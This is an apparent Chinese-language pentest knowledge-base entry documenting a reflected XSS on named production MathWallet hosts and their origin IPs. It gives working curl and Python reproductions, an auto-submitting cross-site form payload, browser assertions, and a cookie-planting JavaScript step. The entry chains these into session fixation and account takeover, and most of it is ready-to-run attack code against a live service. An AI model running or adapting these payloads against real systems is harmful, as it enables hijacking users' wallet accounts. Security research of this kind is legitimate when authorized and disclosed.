# MathWallet s1 / 旧 cloud 源站：404 未挂载路由把 POST 原始 body 逐字节回显进 text/html

## 0. 一句话原理

动作名在路由表里「已注册、实现缺失」→ PHP 走 404 分支，但 404 分支**仍把 `php://input` 的 POST 原始请求体逐字节输出**，不转义、不截断；
响应头又是 `Content-Type: text/html`，且无 `CSP` / `X-Content-Type-Options` / `X-Frame-Options`。
所以 **HTTP 404 不影响浏览器解析**：请求体里的 `<script>` / `<img onerror>` / `<svg onload>` 会在目标源上被当作真实标签执行。

两个部署同现：`s1.mathwallet.org`（源站 47.251.10.66:80）与旧 cloud 源站（47.243.103.241:443，SNI `cloud.mathwallet.org`）。

## 1. 前置条件

- 能直连源站；本机若有 `http_proxy/https_proxy`，一律加 `--noproxy '*'`，否则会拿到代理页/被 TLS 重置造成假阴性。
- **无需**账号 / Cookie / Token / 签名，匿名可达。
- body 必须是 `Content-Type: text/plain` 或裸 body：
  - `application/x-www-form-urlencoded` → `<` 被编成 `%3C`，回显也是 `%3C`，失效；
  - `application/json` → 双引号被转义成 `\"`，属性被打断。
- 浏览器侧投递必须由页面自动提交 `enctype="text/plain"` 的跨站表单（POST body 无法放在链接里）。

## 2. 三个等价入口

| # | 形态 | 请求 |
|---|---|---|
| 1 | PATH_INFO（s1） | `POST http://s1.mathwallet.org/index.php/apiUser/forgetGoogleAuth/x.php?v=1.0` |
| 2 | 头改写（s1） | `POST http://s1.mathwallet.org/index.php?v=1.0` + `X-Rewrite-URL: /apiUser/forgetGoogleAuth` |
| 3 | 旧 cloud 源站 | `POST https://cloud.mathwallet.org/api/apiUser/forgetGoogleAuth?v=1.0` |

`x.php` 只是 PATH_INFO 的占位段，任意值均可；动作名换成其他「已注册但未实现」的动作同样成立（判据是 404 + 逐字节回显，不是某个具体动作的业务逻辑）。

## 3. curl / python 复现（s1 直连源站，仅 Host 头）

```bash
B='zzq29289=<script>window.__mw=document.domain</script><img src=x onerror="window.__mwi=1">q="d1"'

curl -sS --noproxy '*' -D - \
  -H 'Host: s1.mathwallet.org' \
  -H 'Content-Type: text/plain' \
  --data "$B" \
  'http://47.251.10.66/index.php/apiUser/forgetGoogleAuth/x.php?v=1.0'
```

实测响应头：

```
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/7.4.0
（无 Content-Security-Policy / X-Content-Type-Options / X-Frame-Options）
```

正文与请求 body 逐字节相同。判据用 sha256 对照，比肉眼看更可靠：

```python
import hashlib, requests
B = b'zzq29289=<script>window.__mw=document.domain</script><img src=x onerror="window.__mwi=1">q="d1"'
r = requests.post('http://47.251.10.66/index.php/apiUser/forgetGoogleAuth/x.php?v=1.0',
                  data=B, headers={'Host': 's1.mathwallet.org', 'Content-Type': 'text/plain'},
                  proxies={'http': None, 'https': None}, timeout=10)
assert r.status_code == 404
assert 'text/html' in r.headers['Content-Type']
print('byte_identical =', hashlib.sha256(B).hexdigest() == hashlib.sha256(r.content).hexdigest(),
      'len =', len(r.content))
```

实测两条 body 均逐字节相同、无截断：
- 140B → sha `7fe6f955…`
- 2247B（含 `<svg onload>` + 700 字符 PAD + `</script>` + 闭合后的 `<iframe>` + 尾部标记）→ resp_len=2247，sha `d8691bbe080498fd1852b7a127ebfea2ec6df19236ed9f76e526bd2d1f850efe`，与请求体 sha 完全相同。

等价头形态（37B）：`POST /index.php?v=1.0` + `X-Rewrite-URL: /apiUser/forgetGoogleAuth`，body `face=<任意>` → 404 / 37B / 逐字节（sha `89cb4aef…`）。

旧 cloud 源站：`POST /api/apiUser/forgetGoogleAuth?v=1.0` + 同 body → 404 / 37B / 逐字节，`Server: nginx/1.20.1`、`X-Powered-By: PHP/7.4.0`。
CloudFront/DNS 异常时直打源站：`curl --connect-to cloud.mathwallet.org:443:47.243.103.241:443` 或 raw CONNECT 后按 SNI `cloud.mathwallet.org` 握手，保留 Host。

## 4. 浏览器侧判据（必须做，curl 只证明回显）

验证者页面：

```html
<form method="POST" enctype="text/plain"
      action="http://s1.mathwallet.org/index.php/apiUser/forgetGoogleAuth/x.php?v=1.0">
  <input type="hidden" name="zzq29289"
         value='<script>window.__mw29289=document.domain;document.title="MW29289_"+document.domain</script><img src=x onerror="window.__mw29289img=1">'>
</form>
<script>document.forms[0].submit()</script>
```

无头 Chrome + Playwright 断言：

```
主文档 HTTP 404
document.contentType === "text/html"
document.domain === "s1.mathwallet.org"
window.__mw29289 === "s1.mathwallet.org"      # <script> 真的执行了
window.__mw29289img === 1                    # onerror 也执行了
document.title === "MW29289_s1.mathwallet.org"
```

404 状态下以上断言全部成立 ⇒ 这是**反射型 output encoding 缺失导致的同源脚本执行**，不是静态 HTML 注入。

## 5. 链式价值：等价于会话预置/固定入口

同一源上已确认可写 `Domain=.mathwallet.org` 的 `PHPSESSID`（非 HttpOnly），且旧 cloud 网关采纳客户端自选 PHPSESSID、登录后不轮换（见 kb：
`mathwallet-s1-phpsessid-domain-cookie-plant-session-fixation`、`mathwallet-cloud-phpsessid-session-fixation-cross-deploy`）。

因此在本条反射点执行的 JS 可直接：

```js
document.cookie = 'PHPSESSID=<自选26位小写字母数字>; domain=.mathwallet.org; path=/';
```

之后受害者访问 cloud 侧即落在攻击者已知的会话上；登录不轮换 ⇒ 会话固定 → 账号接管。
这条 404 反射点与已确认的 dangerUrlFilter GET 反射（kb `mathwallet-s1-dangerurlfilter-domain-reflect-html-injection`）在链条上等价，但**入口形态不同、且不需要 GET 参数编码技巧**。

## 6. 阴性面（避免误报，也避免白费功夫）

- `apiUser/forgetGoogleAuth` 这个动作本身**没有挂载**：带自控会话前后，`apiSecurity/googleAuthBind`（66B secret `<REDACTED>`）与 `apiVpos/mine`（1350B / 863B）的响应写前写后**逐字节不变** ⇒ 无解绑、无账号数据变更。本条的价值只在反射面，不在该动作的业务逻辑。
- 其他测试过的路由若返回 93B「您的请求无效」或 `errCode=8001/8005`，属正常校验分支，不回显 body，不要当成本条。

## 7. 失败/误判排查

| 现象 | 原因 / 处理 |
|---|---|
| 只看到 `%3C` | body 被 urlencoded 序列化 → 改 `text/plain` 或裸 body |
| 双引号变成 `\"` | 用了 `application/json` |
| 返回 93B「您的请求无效」 | 动作名/路由写错，未进入 404 反射分支 |
| 返回 200 且尾部是业务 JSON | 该动作真实挂载，属于 200 通道（kb `mathwallet-s1-post-body-php-input-text-html-reflect-6-action`） |
| 浏览器里标签不建节点 | 中间层把 Content-Type 改成 `application/json`，或新增了 CSP |
| 完全无响应 / 代理页 | 本机代理按 Host 分流 → 先 `--noproxy '*'` 对照；cloud 侧再试直打源站 IP + SNI |
| 404 就以为不通 | **本条的核心纠正**：该实现的 404 分支照样逐字节回显，404 不是判否依据，要看 body 与 Content-Type |

## 8. 与 KB 既有条目的关系

- `mathwallet-s1-post-body-php-input-text-html-reflect-6-action`（id 931）：同机制，但那是 **200 已挂载动作**（6 个 API），且该条把「404/SPA 页」列为失败原因。本条是 **404 未挂载路由** 上的新触发面，并给出跨部署（旧 cloud 源站）证据；遇到 404 不要按 931 的排查表判死，改按本条验 body。
- `mathwallet-s1-dangerurlfilter-domain-reflect-html-injection`（id 849）：GET query 参数经 `json_encode` 反射，需要单引号/`&#47;` 编码技巧；本条吃 POST 原始 body，双引号/斜杠保真。
- `mathwallet-s1-phpsessid-domain-cookie-plant-session-fixation`（id 860）/ `mathwallet-cloud-phpsessid-session-fixation-cross-deploy`（id 844）：本条的链式下游。

## 9. 产物

原始报文与 JSON：`/opt/artex/data/tasks/235/i29289/`（EVIDENCE_i29289.md、s1_*.raw、cloud_*.raw、reflect_*.json、headless_29289b.json）。